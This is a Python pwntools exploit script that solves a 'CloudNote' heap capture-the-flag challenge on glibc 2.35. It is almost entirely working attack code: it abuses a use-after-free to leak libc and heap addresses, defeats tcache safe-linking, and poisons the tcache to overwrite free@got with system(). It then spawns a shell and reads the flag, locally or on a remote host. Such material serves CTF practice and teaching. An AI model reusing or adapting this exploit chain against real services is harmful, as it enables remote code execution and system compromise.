#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CloudNote exploit (glibc 2.35 / Ubuntu 22.04)

Vulnerability: delete_note() calls free() but never clears notes[idx].data,
so show_note()/edit_note() keep working on a freed chunk (UAF read + UAF write)
and a chunk can even be freed twice.

Exploit chain:
  1. UAF read a chunk freed into the unsorted bin      -> libc leak (main_arena+0x60)
  2. UAF read a chunk at the tail of a 0x20 tcache bin -> heap leak (safe-linked fd)
  3. UAF write the safe-linked fd of the tcache head   -> tcache poisoning
  4. malloc() twice: take the poisoned chunk, then the fake chunk at the GOT
  5. overwrite free@got with system()
  6. free() a note whose content is "/bin/sh"           -> shell -> cat flag.txt
"""
import os
import re
import sys

from pwn import *

HERE = os.path.dirname(os.path.abspath(__file__))
CHAL_DIR = os.path.abspath(os.path.join(HERE, "..", "challenge"))
BIN = os.path.join(CHAL_DIR, "cloudnote")
LIBC = os.environ.get("LIBC", "/lib/x86_64-linux-gnu/libc.so.6")

context.update(arch="amd64", os="linux", log_level="info")

elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)

# ---------------------------------------------------------------------------
# constants measured on the target image (Ubuntu 22.04, glibc 2.35-0ubuntu3.15)
#   * heap layout with the allocation order used below:
#       [tcache_perthread_struct 0x290] A(0x500) B(0x20) C(0x20) D(0x20)
#       A data = heap+0x2a0, B data = heap+0x7a0, C data = heap+0x7c0,
#       D data = heap+0x7e0
#   * unsorted bin fd/bk of a freed chunk = main_arena + 0x60
#       main_arena offset in libc = 0x21ac80  ->  fd offset = 0x21ace0
# ---------------------------------------------------------------------------
C_DATA_OFF = 0x7C0          # tcache tail chunk  (freed first)
D_DATA_OFF = 0x7E0          # tcache head chunk  (freed second, will be poisoned)
UNSORTED_FD_OFF = 0x21ACE0  # main_arena + 0x60 - libc base

FREE_GOT = elf.got["free"]
# free@got = 0x404018 is only 8-byte aligned.  glibc 2.35's tcache fast path
# rejects chunks that are not 16-byte aligned
# (malloc(): unaligned tcache chunk detected), so the fake chunk is placed
# 8 bytes lower: 0x404010 = .got.plt[2].  The 16-byte write therefore lands on
# GOT[2] and free@got.  GOT[2] is the lazy-binding resolver slot, and by this
# point every libc function called later (puts/printf/read/atol) is already
# resolved, so clobbering it is harmless.
FAKE_GOT = FREE_GOT - 8     # 0x404010, 16-byte aligned fake chunk -> free@got


def start():
    if args.REMOTE:
        host, port = args.REMOTE.split(":")
        return remote(host, int(port))
    return process(BIN, cwd=CHAL_DIR)


io = start()


def create(idx, size, data):
    io.recvuntil(b"> ")
    io.sendline(b"1")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"size> ")
    io.sendline(str(size).encode())
    io.recvuntil(b"data> ")
    assert len(data) == size, "content length must equal requested size"
    io.send(data)


def edit(idx, data):
    io.recvuntil(b"> ")
    io.sendline(b"2")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"data> ")
    io.send(data)


def show(idx, size):
    io.recvuntil(b"> ")
    io.sendline(b"3")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"content: ")
    return io.recvn(size)


def delete(idx):
    io.recvuntil(b"> ")
    io.sendline(b"4")
    io.recvuntil(b"slot> ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"note removed")


# ---------------------------------------------------------------------------
# 1. heap feng shui
# ---------------------------------------------------------------------------
log.info("allocating chunks")
create(0, 0x4F0, b"A" * 0x4F0)      # A: big chunk, later freed into unsorted bin
create(1, 0x18, b"B" * 0x18)        # B: guard chunk, keeps A away from top
create(2, 0x18, b"C" * 0x18)        # C: tcache tail
create(3, 0x18, b"D" * 0x18)        # D: tcache head, will be poisoned

# a note holding the command we want free() to execute
create(7, 0x30, b"/bin/sh\x00".ljust(0x30, b"\x00"))

# ---------------------------------------------------------------------------
# 2. libc leak: free A (size 0x500 > tcache max), unsorted bin writes
#    fd = bk = main_arena + 0x60 into A's user data
# ---------------------------------------------------------------------------
log.info("leaking libc through the unsorted bin")
delete(0)
leak = show(0, 0x4F0)
main_arena_unsorted = u64(leak[0:8])
libc_base = main_arena_unsorted - UNSORTED_FD_OFF
libc.address = libc_base
log.success("unsorted fd  = %#x", main_arena_unsorted)
log.success("libc base    = %#x", libc_base)
log.success("system       = %#x", libc.sym["system"])
assert libc_base & 0xFFF == 0, "libc base should be page aligned"

# ---------------------------------------------------------------------------
# 3. heap leak: free C then D into tcache[0x20].
#    C ends up at the tail:  C->fd = (C >> 12) ^ NULL = C >> 12
# ---------------------------------------------------------------------------
log.info("leaking the heap through tcache safe-linking")
delete(2)
delete(3)
leak = show(2, 0x18)
tc_fd = u64(leak[0:8])
heap_base = tc_fd << 12
c_addr = heap_base + C_DATA_OFF
d_addr = heap_base + D_DATA_OFF
log.success("tcache fd    = %#x", tc_fd)
log.success("heap base    = %#x", heap_base)
log.success("C data       = %#x", c_addr)
log.success("D data       = %#x", d_addr)
assert (c_addr >> 12) == tc_fd and (d_addr >> 12) == tc_fd

# ---------------------------------------------------------------------------
# 4. tcache poisoning: overwrite D->fd so that the next-next malloc returns
#    our fake chunk address.  D->fd = target ^ (D >> 12).
#    The tcache count is 2, so two malloc() calls are served from the list:
#    first D, then the fake chunk.
# ---------------------------------------------------------------------------
target = FAKE_GOT
poison = target ^ (d_addr >> 12)
log.info("poisoning tcache: D->fd = %#x (target %#x)", poison, target)
edit(3, p64(poison) + p64(0) + p64(0))

log.info("popping the real chunk, then writing to the GOT")
create(5, 0x10, b"P" * 0x10)                       # returns D
create(6, 0x10, p64(0) + p64(libc.sym["system"]))  # returns .got.plt+0x10

log.success("free@got(%#x) -> system", FREE_GOT)

# ---------------------------------------------------------------------------
# 5. free("/bin/sh") == system("/bin/sh")
# ---------------------------------------------------------------------------
log.info("triggering free(\"/bin/sh\")")
io.recvuntil(b"> ")
io.sendline(b"4")
io.recvuntil(b"slot> ")
io.sendline(b"7")

io.sendline(b"cat flag.txt; echo __SHELL_OK__")
out = io.recvrepeat(1.5)
io.sendline(b"exit")

text = out.decode("latin-1", "replace")
print(text)
m = re.search(r"flag\{[^}]*\}", text)
if not m:
    log.failure("no flag captured")
    sys.exit(1)

log.success("flag = %s", m.group(0))
io.close()
